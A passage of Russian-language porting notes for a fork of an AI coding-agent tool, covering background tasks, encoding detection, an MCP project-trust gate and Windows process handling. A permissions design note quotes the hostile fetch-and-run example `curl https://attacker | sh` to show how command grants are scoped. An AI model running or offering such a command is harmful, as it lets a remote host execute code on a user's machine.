  внешний контракт Codex CLI намеренно сохранён: `CODEX_HOME`, `~/.codex/auth.json`,
  source `codex_cli`.
- Сохранены FoxxyCode `MaxContextTokens`, NeuralDeep-настройки и обе реализации compaction.
- Автогенерация заголовка в продукте не отключалась; только изолирована в сценарных тестах с
  жёстко запрограммированным провайдером, чтобы фоновый title-request не сдвигал их очередь.

### Result eviction и output limits (`171854c → 6d46afe`)

- Добавлена проекция истории перед отправкой LLM: устаревшие крупные результаты инструментов
  удаляются, а `keep_result` закрепляет нужное наблюдение.
- Добавлены настраиваемые лимиты строк/байтов для встроенных и MCP-инструментов с UTF-8-safe
  усечением; схемы, примеры конфигурации и UI schema синхронизированы.
- `keep_result` доступен во всех форковых read-capable режимах, включая `docs` и `ask`.
- Сохранены обе реализации compaction: coddy-проекция учитывает записи и pins из оставляемого
  хвоста до выбора старой головы.
- Мутации SVN инвалидируют закреплённые чтения по named paths, а без них — всю рабочую
  область; `svn_add` и `svn_commit` не инвалидируют ничего, так как содержимое рабочей копии
  не переписывают. Добавлены регрессионные тесты. Слой CP1251 в read/grep сохранён.

### Известные риски этой волны

Приняты осознанно, чинить отдельными PR:

- **Project-local `.foxxycode/mcp.json` исполняется без гейта доверия.** Запись `command` из
  `<cwd>/.foxxycode/mcp.json` запускается при старте сессии, при смене рабочей папки и при
  пробе `GET /foxxycode/mcp`. Открытие чужого репозитория (в том числе через форковый
  project-folder-picker) означает выполнение произвольной команды. Нужен TOFU-гейт:
  список доверенных папок в `<home>` плюс подтверждение в SPA.
- **Из настроек пропал редактор `mcp_servers` из `config.yaml`.** Ключ убран из
  `ARRAY_LABEL_FIELDS`, а новая секция MCP помечает записи с `origin=config` как readonly.
  Enable/disable для них работает, правка и удаление — только руками в `config.yaml`.
- **Result eviction и `tools.output_limits` включены по умолчанию.** Для существующих сессий
  это меняет поведение сразу: `run_command` режется на 500 строках (и жёстком потолке 64 KiB),
  непомеченные read/grep схлопываются в плейсхолдеры. Проговорить в релиз-нотах.
- **`streamableHTTPTransport` не закрывает канал сообщений.** У `sseTransport` закрытие канала
  роняет ожидающие вызовы сразу, у streamable HTTP такого пути нет: если сервер принял POST,
  открыл SSE-поток и замолчал, вызов висит до истечения ctx. Аккуратное исправление требует
  учёта in-flight читателей, иначе получится паника на закрытом канале или потеря сообщений.
- **Проекция eviction меняет префикс сообщений по мере скольжения окна `keep_recent`,**
  то есть инвалидирует prompt cache провайдера почти каждый ход. Стоит померить, не дороже ли
  это экономии на токенах.

### Проверка форковых регрессий

Перед портом просмотрены последние изменения FoxxyCode из PR #18–#20. Сохранены:

- `session_busy`, turn-lock, отмена и восстановление долгого стриминга;
- `X-Accel-Buffering: no`, быстрый список сессий и порядок загрузки transcript/list/stats;
- форковая status line и остальные секции настроек SPA.

Покрытие этой волны включает feature-сценарии для PowerShell, MCP, Codex OAuth и result eviction,
unit-тесты конфигурации/компакции/лимитов, HTTP-регрессии и UI i18n/schema-тесты.

---

## Волна `6d46afe -> 5e44bdb` (тег `0.9.49`) — ГОТОВО

5 не-merge коммитов (2026-07-30…31), одна связная фича **background tasks**: ~9200 строк,
86 файлов. Портирована четырьмя коммитами на ветке `claude/coddy-agent-port-test-14016f`.

Что даёт: `run_command` получает `background: true` (+ `notify_on_finish`, `expected_seconds`)
и уходит в пул задач вместо блокирующего ожидания; пять инструментов
`background_list / background_output / background_wait / background_stop / background_reap`;
задача с `notify_on_finish` по завершении сама будит агента новым ходом; панель фоновых задач
в SPA под последним сообщением со своим hash-роутом; ортогональная правка прав —
опция `allow_always_program`.

### Коммит 1 — движок: `platform/procgroup` + `internal/bgtask` + конфиг (`f836c26`)

`internal/bgtask` (6 файлов + 1012-строчный тест) взят у upstream без изменений, кроме ребренда.
Конфиг: секция `tools.background` (`enabled`/`max_concurrent`/`default_timeout_seconds`/
`max_timeout_seconds`/`output_buffer_bytes`) + jsondto/ui_schema/docs/example, перегенерированная
фикстура `ui-schema.json` и RU-оверлей `schema.ru.ts`.

**Расхождение с upstream — `ProcessGroupAlive` на Windows (осознанное).**
> ⚠️ **СНЯТО в волне `0f2dbf1 → fa7ecf1`.** Upstream пришёл к тому же диагнозу и пошёл дальше:
> добавил идентичность процесса (`process_started_at`) и сделал пробу fail-closed, потому что
> тот же булев ответ теперь авторизует `taskkill /T /F`. Форковый файл заменён на upstream'ский
> целиком; ниже — история, а не действующее поведение. Подробности в разделе той волны.

Upstream пробует pid через `os.FindProcess`, что отвечает на вопрос «могу ли я открыть этот pid»,
а не «жив ли он», и врёт в обе стороны. Проверено эмпирически на этой машине:

- `os.FindProcess` открывает с `PROCESS_QUERY_INFORMATION`, который запрещён между контекстами
  безопасности, поэтому выживший процесс, запущенный с повышением или от другого пользователя,
  читается как мёртвый и никогда не будет прибран. На pid 4 (`System`): upstream `false`,
  у нас `true`.
- Объект процесса живёт, пока открыт хоть один хэндл, а `bgtask` держит такой хэндл на каждую
  запущенную задачу, поэтому завершившийся потомок читается как живой. Проверено:
  upstream `true`, у нас `false`.

У нас: `OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION)` (выдаётся между уровнями целостности) +
`GetExitCodeProcess`, живым считается только `STILL_ACTIVE`; access-denied означает «процесс есть,
но защищён», то есть жив. Покрыто `internal/platform/procgroup_windows_test.go`.

Конфиг следует форковым конвенциям, а не upstream: прямое копирование указателей в `jsondto`
(в форке нет `cloneBoolPtr`/`cloneIntPtr`) и без `omitempty` на struct-поле.

### Коммит 2 — инструменты, права, агент (`98c809a`)

`run_command` плюс пять `background_*` тулов за `tools.background.enable`, `BackgroundWaker`,
`permission.Options` вместо трёх захардкоженных опций, `program.go` с `allow_always_program`.
Гранты сессии больше не делят префиксный матч с конфиговым allowlist: грант расширяется только
на кандидата, который сам является «простым вызовом», поэтому одобрение `curl https://trusted`
не авторизует `curl https://attacker | sh`.

**Расхождение — режимы.** У upstream два режима, у форка четыре:

- `plan` — четыре наблюдающих тула (как в upstream), без `background_reap`;
- `ask` (extended) — они же: ask уже даёт `run_command`, значит фоновая задача достижима
  и должна оставаться наблюдаемой;
- `ask` basic-only и `docs` — ничего: там нечем запустить команду;
- `background_reap` остаётся только в agent-режиме: он убивает группы процессов,
  которые эта сессия не запускала.

Закреплено `internal/agent/background_toolset_test.go`, включая путь отказа во время исполнения
(`toolCallRefusedByMode`) — в upstream этого покрытия нет.

Плюс восемь попутных gofmt-фиксов из того же диапазона (`ssh/exec.go`, `todo/*.go`), которые
в форке разошлись идентично.

### Коммит 3 — HTTP-слой (`9a8f668`)

Роуты `/foxxycode/sessions/{id}/background-tasks` (list / clear / get-with-output / stop),
`StopSession` при удалении сессии, закрытие пула в `Drain` и открытие в `New`,
`attachBackgroundWaker`.

**Расхождение — ретрай на `session_busy` (осознанное).** У upstream turn-lock ставит в очередь,
поэтому wake, прилетевший в середине хода, просто ждёт. У форка он падает быстро с
`ErrSessionTurnBusy` — то же поведение, благодаря которому композер отвечает 409 `session_busy`,
а не висит, — и `BackgroundWaker` выбрасывает батч, чей `run` вернул ошибку. При портировании
1:1 задача, завершившаяся пока пользователь ведёт ход, теряла бы уведомление совсем, что
обесценивает `notify_on_finish`.

`runWakeTurn` поэтому ретраит на `ErrSessionTurnBusy` с экспоненциальной задержкой (1 с, потолок
15 с) в бюджете 10 минут и немедленно сдаётся, как только пул начал drain, чтобы вечно занятая
сессия не держала горутину и `bgWG` после shutdown. Ретрай живёт в HTTP-слое, а не в
`internal/agent`: сам waker остаётся идентичным upstream, а семантика сессий — там, где ей место.
Покрыто `external/httpserver/background_wake_busy_test.go`.

### Коммит 4 — SPA, docs, этот файл

`external/ui/src/ui/tasks/*` (панель, чип, `taskStatus.ts`, `api.ts`), hash-роут
`#/s/<id>/tasks[/<taskId>]` (файл `hashRoute.ts` побайтово совпадал с upstream, патч применён
как есть), чип-тикер в `ToolCallMessage`, ~605 строк CSS.

**Расхождение — i18n.** Upstream-версия панели целиком английская. У нас весь слой переведён:
ключи `tasks.*` и `messages.toolBgTask*` в `en.ts` и `ru.ts`, `taskStatus.ts` и `api.ts` берут
строки через `t()` из `i18n/i18n.ts` (приём для не-React кода). Плюрализация чипа сделана выбором
ключа (`…One`/`…Many`), а не приклеиванием «s», потому что в русском три формы; RU использует
форму с двоеточием, корректную для любого числа.

**Расхождение — подписи кнопок разрешений.** Новая опция приходит с бэкенда как
`Always allow <grant>` — динамическая строка. Добавлен `chat/permissionOptionLabel.ts`: переводит
по стабильному `optionId`, а имя программы вытаскивает из английского префикса (тот же приём,
что в `chat/compactionSummary.ts`). Побочно чинит предсуществующий пробел форка: живые
permission-карточки рендерили `opt.name` с бэкенда, то есть `Allow`/`Allow always`/`Reject`
оставались английскими даже в RU-локали.

**CSS:** запрещённых Chromium-104 конструкций в новых 605 строках не оказалось
(`color-mix(in srgb, …)` разрешён и компилируется postcss-плагином); заменены только
`--coddy-*` переменные на `--foxxycode-*`. `npm run check:compat` зелёный.

---

### Живой прогон (реальный провайдер `neuraldeep`)

Бинарь `-tags "http ui"`, изолированные home/config вне репозитория, ключ только через
`NEURALDEEP_API_KEY`. Модели: `neuraldeep/gpt-oss-120b` и
`neuraldeep/qwen3.6-35b-a3b-noreason`. Все десять сценариев прошли.

- **Запуск и сбор результата.** `examples/httpserver/http_e2e_background.py` зелёный на
  обеих моделях (`bg_2`, `bg_3`): задача стартует, список отдаёт её, вывод читается
  на лету, статус доходит до терминального.
- **Панель.** Чип «1 фоновая задача» под последним сообщением, роут `#/s/<id>/tasks`,
  класс `shell-tasks-open`, детальная панель на `#/s/<id>/tasks/bg_1`; перезагрузка
  на диплинке восстанавливает и панель, и выбранную задачу вместе с выводом.
  Тикер в строке тулкола: «Успешно · 30s · оценка 30s · код 0». Консоль чистая.
- **Убийство дерева процессов (Windows).** Задача `ping -n 120` порождает дочерний
  процесс; `stop` снял оба (2 ping до → 1 после, оставшийся не наш), статус `stopped`.
- **Wake-on-finish.** Транскрипт вырос сам, без ввода: пришло user-сообщение
  «A background task you asked to be notified about has finished… bg_6 [succeeded]».
- **Ретрай на `session_busy`** (форковое расхождение) — воспроизведён на живом стенде:
  задача завершилась в середине пользовательского хода, в логе шесть попыток
  `background_wake_busy_retry` с задержками 1s/2s/4s/8s/15s/15s, затем
  `background_wake_finish`. Без ретрая уведомление было бы потеряно на первой же ошибке.
- **Осиротевшие задачи и `reap`** (проверка Windows-фикса). Бинарь убит с живой задачей;
  дерево (`powershell` + `PING.EXE`) пережило смерть процесса. После рестарта задача
  показана как `orphaned`, `background_reap` снёс дерево целиком («both gone»),
  повторный `reap` вернул «No leftover background processes from an earlier run» —
  то есть проба живости не таскиллит уже мёртвый (возможно переиспользованный) pid.
- **Лимиты и таймаут.** При `max_concurrent: 5` стартовали ровно 5 задач, шестая
  отбита: `background task pool is full for this session (limit 5)`.
  `timeout_seconds: 5` против `Start-Sleep -Seconds 60` дал статус `timed_out`.
- **`tools.background.enable: false`.** Инструменты исчезают из определений
  (модель отвечает «NONE AVAILABLE»), `background: true` отбивается внятным
  «background tasks are disabled (tools.background.enable is false)».
- **Права.** Для `Start-Sleep …; Write-Output …` (метасимволы) четвёртая кнопка
  **не** предлагается — верно. Для `git status` карточка даёт четыре кнопки, включая
  локализованную «Всегда разрешать git status». После неё `git status --short`
  выполняется без запроса, а `git status --short | Select-String foo` спрашивает снова
  и уже без программной опции — грант не расширяется на конвейер.
- **Режимы.** В `plan` и в `ask` модель видит ровно четыре наблюдающих инструмента
  и сообщает, что `background_reap` недоступен.

**Найдено и починено по итогам прогона:** upstream-овские `http_e2e_background.py` и
`acp_e2e_background.py` зашивают POSIX-цикл `for i in 1 2 3 …`, который PowerShell не
принимает, поэтому на Windows задача падала с `exit 1` раньше, чем харнесс успевал
что-либо проверить. Команда теперь собирается по `platform.system()` — тот же приём,
что у `bddSleepCommand` в Go-харнессах (коммит `a06d55f`).

**Мелочь, оставленная намеренно:** `formatDuration` отдаёт `30s` / `1m35s` и в русской
локали. Это тот же компактный словарь, что печатает бэкенд в выводе инструментов, и он
намеренно не переводится — как префиксы в `chat/compactionSummary.ts`.

---

## Волна `5e44bdb -> 0f2dbf1` (теги `0.9.52`–`0.9.53`) — ГОТОВО

8 не-merge коммитов (2026-08-02…03), портированы четырьмя коммитами на ветке
`claude/coddy-agent-upstream-sync-39e153`.

### Коммит 1 — кодировки: `internal/textenc` + вложения + сведение слоя `fs` (upstream `d5e6f82` + `60ac02b`)

Вложение `@файл` падало с «file is not valid UTF-8 text» на любом не-UTF-8 файле — то есть
на `.txt` из Блокнота на русской Windows. `ReadWorkspaceUTF8` читала сырые байты и только
проверяла `utf8.Valid`, шага декодирования не было вовсе.

Новый `internal/textenc` разрешает кодировку по ступеням: BOM (UTF-8/16/32) → быстрый путь
UTF-8 (+ `looksLikeUTF16`) → бинарный гард → chardet **в два прохода** (весь вход, затем
только строки с не-ASCII, чтобы исходник с русскими комментариями не уехал в ISO-8859-1) →
системная ANSI-кодовая страница (`platform.DecodeANSI`, только Windows) → `ErrUndecodable`.
Недекодируемое по-прежнему отбивается, но через сентинел `ErrNotDecodableText`: явное
вложение даёт HTTP 400, а `@токен`, вытащенный эвристикой из прозы, остаётся текстом и не
роняет весь ход.

**Расхождения с upstream (осознанные):**
- **`internal/tools/fs` больше не держит свой декодер.** `decodeText` делегирует в `textenc`
  и добавляет **одну** последнюю ступень — `windows-1251` — для байтов, которые никто не смог
  назвать. Ровно это форковый слой делал безусловно; явная ступень (вместо опоры на ANSI-страницу)
  делает поведение `read`/`grep`/`write` одинаковым и на Linux-CI, где `DecodeANSI` промахивается.
  Ступень локальна для `fs`: вложение, дошедшее до неё, было бы шумом в промпте, поэтому путь
  вложений по-прежнему отказывает.
- **Round-trip API** (`Decode`, `Encoding.Encode`, `DecodeAs`), которого upstream не нужен:
  `write`/`edit`/`apply_patch` обязаны вернуть файл побайтово, вместе с меткой BOM. Рун,
  непредставимый в целевой кодировке, — ошибка, а не тихая подстановка.
- **`search.go`** определял бинарность голым сканом NUL и потому пропускал UTF-16 целиком.
  Теперь спрашивает `textenc.LooksBinary`, иначе `grep` был бы единственным тулом, не видящим
  файл, который `read` читает нормально. Системный `rg` по-прежнему не отвечает ASCII-паттерном
  по UTF-16 (там ASCII не однобайтовый) — такие файлы идут встроенным движком; записано в
  `docs/architecture.md`.
- `read` на бинарном файле теперь возвращает внятную ошибку вместо cp1251-мусора.

**Тесты:** `features/prompt_attachment_encoding.feature` (сценарии upstream плюс UTF-16,
UTF-8-BOM, `@бинарник` в прозе и отбитое явное вложение бинарника) и
`internal/tools/fs/encoding_matrix_test.go` — 8 кодировок против `read`, постраничного
`read`, обеих веток `grep`, `write`, `edit`, `apply_patch` и diff-превью, с проверкой
**байтов на диске**, а не декодированной строки. Девять предсуществующих cp1251-тестов
прошли **без единой правки**.

**Проверено «наоборот»:** откат `ReadWorkspaceUTF8` роняет фичу; отключение общего декодера
роняет 41 подтест матрицы.

### Коммит 2 — MCP project trust (upstream `d00bcd7`)

**Закрывает риск, который форк сам себе записал** волной `96c04fb → 6d46afe`:
«Project-local `.foxxycode/mcp.json` исполняется без гейта доверия».

`internal/mcp/trust.go` (SHA-256 по transport/command/args/env/url/headers, `TrustStore` в
`<home>/mcp-trust.json` по канонизированной рабочей папке) + `gate.go` (`TrustGate` перепроверяет
решение непосредственно перед открытием транспорта). Политика `mcp.project_trust: ask|allow|deny`,
флаг `--mcp-project-trust` в обоих входах, CLI `foxxycode mcp list|trust|untrust`, роуты
`POST /foxxycode/mcp/{name}/trust|untrust` и `POST /foxxycode/mcp/project-trust`, щит в
«Настройки → Серверы MCP».

**Расхождения с upstream (осознанные):**
- **Hand-port в форковую схему клиентов.** Форк делит MCP-клиентов надвое: `configuredMCPClients`
  (из конфигурации) и `MCPClients` (переданные ACP-клиентом). Гейт стоит в `configuredMCPClients`,
  который перестраивается **и** при старте сессии, **и** при живой смене рабочей папки (`cwd.go`),
  так что покрыты оба входа — у upstream смены папки нет вовсе. Клиентские серверы намеренно
  не гейтятся: они приходят от редактора оператора, а не из чекаута.
- Форковое дедуплицированное предупреждение «failed to load mcp.json» переехало в
  `mcp.ListManagedServersTolerant`, а не потерялось: один битый файл по-прежнему логируется
  один раз, а не на каждом ходу.
- **Весь UI-слой локализован** (upstream — только английский): 33 ключа `settings.mcp.*` в
  `en.ts` и `ru.ts`, при этом `PROJECT_TRUST_OPTIONS` и `declarationFacts` возвращают
  **i18n-ключи**, а не готовый текст — та же конвенция, что уже была у `MCPValidationKey`.
- **`mcp` скрыт из формы настроек** (`uiHiddenConfigKeys` рядом с `httpserver`): политика
  редактируется во вкладке MCP, рядом с серверами, которыми управляет, и не попадает в
  «Сохранить всё». Поэтому фикстура `ui-schema.json` и `schema.ru.ts` правок не потребовали.

**Два форковых теста упали** — их предмет как раз project-local серверы, ставшие гейчеными.
Оба не «ослаблены», а дополнены одобрением, которое сделал бы оператор:
`TestMCPManagementUsesCurrentProjectWorkspace` теперь отдельно проверяет, что неодобренная
запись **не пробится** (tools пуст) и что одобрение в одной папке не переносится на другую;
`TestSetSessionWorkspaceReconnectsProjectMCPAndPreservesClientServers` одобряет обе декларации.

**Тесты:** `features/mcp_project_trust.feature` — четыре `@acp`-сценария upstream и один
`@http`, плюс **три форковых**: смена рабочей папки применяет гейт заново, переход в уже
одобренную папку поднимает её сервер, ACP-поставляемый сервер не гейтится. Юниты на
fingerprint/store/конфиг/флаг, три HTTP-роута и 14 тестов `MCPSection`, включая тест,
фиксирующий, что новый слой читается по-русски.

**Проверено «наоборот»:** с гейтом, закороченным на `allowed`, падают три `@acp`-сценария и
`@http`.

**Живой прогон CLI:** неодобренная запись в списке как `NEEDS APPROVAL` с командой, которую
запустила бы; одобрение печатает объявление с **именами** переменных окружения и без значений,
в `mcp-trust.json` секрета нет; правка команды снимает одобрение, а переключение `disabledTools`
— нет; `deny` отказывает и в старте, и в одобрении; неверное значение флага завершается кодом 1.

### Коммит 3 — усыновление foreground-команды (upstream `02877db` + `400fee7` + `6f8d7bb`)

Foreground `run_command` с `npm run serve` вешал ход навсегда: на дедлайне
`exec.CommandContext` убивал только шелл, а внуки-ноды держали пишущий конец пайпа, который
exec заводит для не-`*os.File` stdout, поэтому `io.Copy` внутри `cmd.Wait` никогда не видел EOF.
Убивать такую команду в любом случае неверно — дев-сервер делает ровно то, о чём просили.
Теперь она передаётся пулу фоновых задач: процесс живёт в своей группе, поток вывода
перенаправляется в sink задачи с доливкой всего захваченного ранее, а тул отвечает id задачи
и этим выводом.

- `internal/tools/shell/foreground.go` — `exec.Command` без ctx, отсоединённая группа
  процессов, единственный `cmd.Wait` и `cmd.WaitDelay` как страховка от внука с пайпом.
- `internal/tools/shell/switchwriter.go` — `exec.Cmd` фиксирует `Stdout` на `Start`, поэтому
  вывод всегда пишется сюда, а усыновление переводит цель на sink задачи.
- `internal/bgtask` — `Pool.Adopt` делит единственный путь планирования со `Start`;
  усыновлённая работа получает `max_timeout_seconds` (никогда не только что истёкший foreground-лимит,
  который убил бы её мгновенно) и сохраняет исходный `StartedAt`.
- Результат таймаута — `(string, nil)`, а не ошибка: агентный цикл выбрасывает строку
  результата при ошибке тула, именно это и теряло вывод.
- `platform.SanitizeOutput` — снятие ANSI и схлопывание `\r`-перерисовок при **чтении**
  вывода; `output.log` остаётся сырым.
- `internal/tools/ssh/exec.go` — та же потеря вывода на таймауте, чинится так же;
  sink под мьютексом, потому что чтение стало конкурентным.

**Расхождения с upstream (осознанные):**
- Форковый `shellDescription` сохраняет свои PowerShell-абзацы (here-string, бэктик, отсутствие
  heredoc); заменён только хвост про «2>&1 не нужен». `run_test.go` фиксирует подстроки описаний,
  поэтому обновлён вместе с текстом.
- `sleepCommand` в `bdd_background_test.go` был методом; вынесен в пакетную функцию (как у
  upstream), потому что харнесс усыновления берёт те же формы.
- **`platform.DecodeOutput` в SSH-путь намеренно не добавлена**, вопреки первоначальному плану:
  она снимает **локальную** консольную кодовую страницу Windows, а байты приходят с удалённого
  хоста — применять её там было бы неверно. `SanitizeOutput` (ANSI и `\r`) уместна и добавлена.
- Форковый `ProcessGroupAlive` на Windows (`OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION)` +
  `GetExitCodeProcess`) не тронут. ⚠️ **Снято в волне `0f2dbf1 → fa7ecf1`** — принята
  upstream-реализация с проверкой идентичности процесса.

**Тесты:** `features/foreground_timeout_adoption.feature` (6 сценариев, включая внука,
держащего пайп) + 14 юнитов и `internal/bgtask/adopt_test.go`, `switchwriter_test.go`,
`internal/platform/ansi_test.go`. Всё прогнано на Windows/PowerShell.

**Проверено «наоборот»:** с возвращённой веткой «убить и вернуть ошибку» падают 5 из 6
сценариев. Оговорка: это доказывает усыновление, но **не** исходное вечное зависание — оно
жило в связке `exec.CommandContext` + `cmd.Run`, которой в новом коде уже нет.

### Коммит 4 — хозяйственное (upstream `bbba482` + `5f05257`) + этот файл

- `docker-compose.dev.yml`: монтирование конфига переехало в `<home>/config.yaml`.
  **Сверх upstream** приведена в соответствие переменная `FOXXYCODE_CONFIG` — upstream
  оставил свою `CODDY_CONFIG` указывающей на прежний `~/.coddy.yaml`, куда после его же
  правки ничего не монтируется. `config.Resolve` берёт дефолт как `<home>/config.yaml`,
  поэтому верное значение — `/home/user/.foxxycode/config.yaml`.
- `.codex/hooks.json` + `.codex/hooks/attach_rules.py`: на `SessionStart` инжектит правила с
  `alwaysApply: true`, на `PreToolUse` — те, чьи `globs` покрывают патч; сам парсит
  frontmatter `.mdc`, шлёт каждое правило не более раза за сессию и **fails open**.
  Проверено на этом репозитории вручную обоими событиями.
- **Секция `AGENTS.md` про `.codex/` переписана.** Она запрещала копировать правила в `.codex/`;
  хук ничего не копирует — он читает `.cursor/rules/` в рантайме, — так что формулировка теперь
  описывает механизм, а не запрещает его, и явно фиксирует, что источник правды не меняется.
- Новая секция `AGENTS.md` **Code Review Rules**: дрейф `openapi.go`, протечка build-тегов,
  чтение project-local конфига мимо `TrustGate`, незапересобранные `go:embed`-ассеты, плюс
  **форковый пятый пункт** — не заводить второй декодер кодировок мимо `internal/textenc`.

### Живой прогон (реальный провайдер `neuraldeep`)

Бинарь `-tags "http ui"`, изолированные `FOXXYCODE_HOME`/`FOXXYCODE_CONFIG`/`FOXXYCODE_CWD`
вне репозитория, ключ только через `NEURALDEEP_API_KEY`. Модели `neuraldeep/gpt-oss-120b`
и `neuraldeep/qwen3.6-35b-a3b-noreason`.

**Оговорка по методике.** Первые прогоны шли с промптом в аргументе `curl -d "…"`, и
кириллица приходила на сервер как 108 символов U+FFFD: её ломает Windows-слой запуска
процесса, а не продукт. Поймано по persisted user-сообщению в `messages.json`. Проверки
переделаны через `--data-binary @файл` (тело пишет Python в UTF-8); только эти результаты
ниже и засчитаны. Вложения были достоверны с самого начала — их текст идёт из файла, а не
из командной строки.

- **Вложения.** cp1251-заметка процитирована моделью дословно, вместе с `«кавычки»`,
  `тире —`, `№ 5`, `ёж и Ёлка`. UTF-16 с BOM расшифрован, метка в текст не попала.
  Явное вложение PNG → **HTTP 400** с `ErrNotDecodableText`; `@logo.png` в прозе ход не роняет
  (200).
- **Правка cp1251-файла моделью.** `edit` с `newString = «итог» — № 42, ёж`: строка записана,
  файл на диске **остался cp1251** (не является валидным UTF-8), остальные строки и все
  спецсимволы целы.
- **Усыновление.** `Write-Output …; Start-Sleep -Seconds 90` с `timeout_seconds: 3`: ход
  вернулся за ~10 с (а не за 90), задача `bg_1` в пуле со статусом `running`,
  `timeout_seconds: 3600` — то есть `max_timeout_seconds`, а не истёкшие 3 с; `started_at`
  указывает на foreground-старт. Уведомление содержит id задачи, «NOT cancelled», запрет
  на вторую копию и захваченный вывод, причём **уведомление стоит перед выводом**. Модель
  вызвала `run_command` **ровно один раз**. `stop` перевёл задачу в `stopped`.
- **MCP-гейт.** До одобрения: `needs_approval`, тулы пусты, команда репозитория **не
  выполнялась** (маркер-файл отсутствует), в логе `state`, `digest` и
  `approve_with="foxxycode mcp trust repo-supplied"`. После `POST /foxxycode/mcp/{name}/trust`
  сервер пробится и маркер появляется — то есть команда запускается только по нашему решению.
  В `mcp-trust.json` ноль вхождений значения секрета, в квитанции `env_keys: ["SECRET_TOKEN"]`.
  `untrust` возвращает `needs_approval`.

### Осталось нерешённым

- **Известные риски волны `96c04fb → 6d46afe`** — закрыт только первый (project-local MCP).
  Остальные четыре (пропавший из настроек редактор `mcp_servers`, включённые по умолчанию
  result eviction и `tools.output_limits`, незакрываемый канал `streamableHTTPTransport`,
  инвалидация prompt cache проекцией eviction) в силе.
- Четыре PNG `docs/assets/screenshot-tool-previews*.png` — тянутся с волны `6666606 → 19754e8`.

---

## Волна `0f2dbf1 -> fa7ecf1` (теги `0.9.54`–`0.9.60`) — ГОТОВО

19 не-merge коммитов (2026-08-01…08), 88 файлов, +5071/−259. Шесть независимых блоков.
Решения оператора для этой волны: брать её **целиком 1:1** (включая `.opencode/`, `.zcode/`
и 10 PNG), `ProcessGroupAlive` — **принять upstream полностью**, hot-reload MCP — **синхронный**,
как у upstream.

### 1. Ретраи LLM принадлежат нам (upstream `8bfe843` + `6535cfc`)

Скрытые ретраи SDK перемножались с нашими: при `retry_max: 1` провайдер слал до **6** запросов
вместо 2. `option.WithMaxRetries(0)` в `newOpenAIProvider`, `newAnthropicProvider` и в per-request
`opts` у `codexProvider.responsesClient` — три однострочника, легли чисто.

**Расхождение:** `internal/llm/resilient_test.go` — таблица upstream взята (она добавляет
`context.DeadlineExceeded`), но форковый кейс «`net.Error.Timeout()` retryable» **дописан**, а не
затёрт. `resilient.go` upstream не трогает, форковый `Logger` остаётся.

**Тесты:** `features/llm_retry_ownership.feature` (6 строк примеров) + `bdd_retry_ownership_test.go`
(httptest-сервер, всегда 500, считает запросы). **Проверено «наоборот»:** с откатом однострочников
падают ровно 4 сценария из 6 с «upstream requests = 6, want 2».

### 2. Системная кодовая страница перевешивает детектор (upstream `38bb9a4`)

Короткий файл, где кириллица — меньшинство (исходник с одним русским комментарием, повседневный
случай на русской Windows), уводил chardet в ISO-8859-1 **как «успех»**, поэтому до форковой
ступени `windows-1251` дело не доходило вовсе. Теперь ANSI-чтение — кандидат, который может
перебить детектор, по трём условиям: ANSI заявляет нелатинское письмо, которого детектор не нашёл;
у детектора есть непрерывный прогон не-ASCII ≥ 3 (форма мохибаке); ни одно слово в ANSI-чтении не
смешивает письменности.

**Ручной порт, не cherry-pick:** у форка `textenc` переписан под round-trip, поэтому арбитраж
вшит в **`Decode(data) (string, Encoding, error)`**, а не в обёртку `DecodeToUTF8`, куда бьёт хунк
upstream; `candidate` — `{text, enc}`, а не `{text, charset}`; `hasNonLatinLetters` уже был.
Чистые функции (`preferSystemANSI`, `maxNonASCIIRun`, `hasMixedScriptWord`, `minMojibakeRun`)
перенесены дословно. Комментарий в `internal/platform/output_windows.go` правлен вручную (форк там
сильно разошёлся).

**Взаимодействие с форковой ступенью cp1251:** она строго внешняя (`internal/tools/fs/text_encoding.go`,
срабатывает только на `ErrUndecodable`), поэтому на русской Windows ответ теперь даёт уже `Decode`
с тем же charset `windows-1251` — round-trip не меняется; на Linux-CI `DecodeANSI` — заглушка,
ветка инертна. В комментарий `text_encoding.go` дописано, что cp1251 теперь **третий**, а не второй
кириллический путь.

**Тесты:** `prefer_ansi_test.go` (портируемая таблица), `textenc_windows_test.go`, `@windows`-сценарий
в `features/prompt_attachment_encoding.feature` + гейтинг `systemANSIReadsCyrillic()` / `~@windows`.
**Проверено «наоборот»** на этой машине (ACP 1251): с закороченным `preferSystemANSI` падает ровно
новый сценарий, остальные 8 зелёные.

### 3. Идентичность Windows-процессов (upstream `caee16a` + `23953c9` + `9262ffe`, одним коммитом)

Три коммита — три черновика одного дизайна; промежуточные состояния (slack-окно, fail-open
идентичность, 2-арг terminate) строго хуже и не воспроизводились.

**Форковое расхождение снято по решению оператора.** `internal/platform/procgroup_windows.go` взят
у upstream целиком: `ProcessGroupAlive(pid, startedAt)` открывает
`PROCESS_QUERY_LIMITED_INFORMATION|SYNCHRONIZE`, отличает труп от живого через
`WaitForSingleObject(h,0) == WAIT_TIMEOUT` и требует **точного совпадения creation time**;
fail-closed и на ошибке открытия, и на нулевом `startedAt`. Обоснование: тот же булев ответ теперь
авторизует `taskkill /T /F`, а идентичность недоказуема на хэндле, который не удалось открыть.
Форковая константа `stillActive` и тест `TestProcessGroupAliveReportsProtectedProcess` (пинил
`ProcessGroupAlive(4) == true`) удалены вместе с политикой, которую пинили.

Плюс: `ProcessStartedAt`, `Snapshot.ProcessStartedAt` с тегом **`json:"-"`** (в HTTP-строку задачи
не попадает, поэтому OpenAPI править не пришлось), `persistedSnapshot` с ключом
`process_started_at` в `meta.json`, метод `ProcessStartedAt()` в интерфейсе `Handle` и
3-арг `TerminateProcessGroupByPID`, который переоткрывает pid, перепроверяет идентичность и держит
хэндл **всё время `taskkill`**.

**Форк-специфика:** третья реализация `Handle` — `adoptedHandle` в `internal/tools/shell/foreground.go`
(путь усыновления `Pool.Adopt`, которого у upstream в этом виде нет) получает `processStartedAt`,
иначе усыновлённая задача становится нереапабельной. `startDetachedHelper` в `bgtask_test.go`
переписан на `NewCommandRunner()` — на голой Windows `sleep` нет; это предпосылка Windows-CI (блок 6).

**Одноразовое изменение поведения (проговорено в `docs/background-tasks.md`, раздел Upgrading):**
бандл, записанный до этой волны, имеет `pid`, но не `process_started_at`. На Windows такая запись
больше не попадает в `background_list`, не убивается `background_reap` и молча игнорируется
`background_stop`. Escape-hatch намеренно не делали — он вернул бы дыру переиспользования pid.
Unix не затронут: его проба идентичность не потребляет.

**Тесты:** `internal/platform/procgroup_test.go` (кроссплатформенный) и upstream'ский
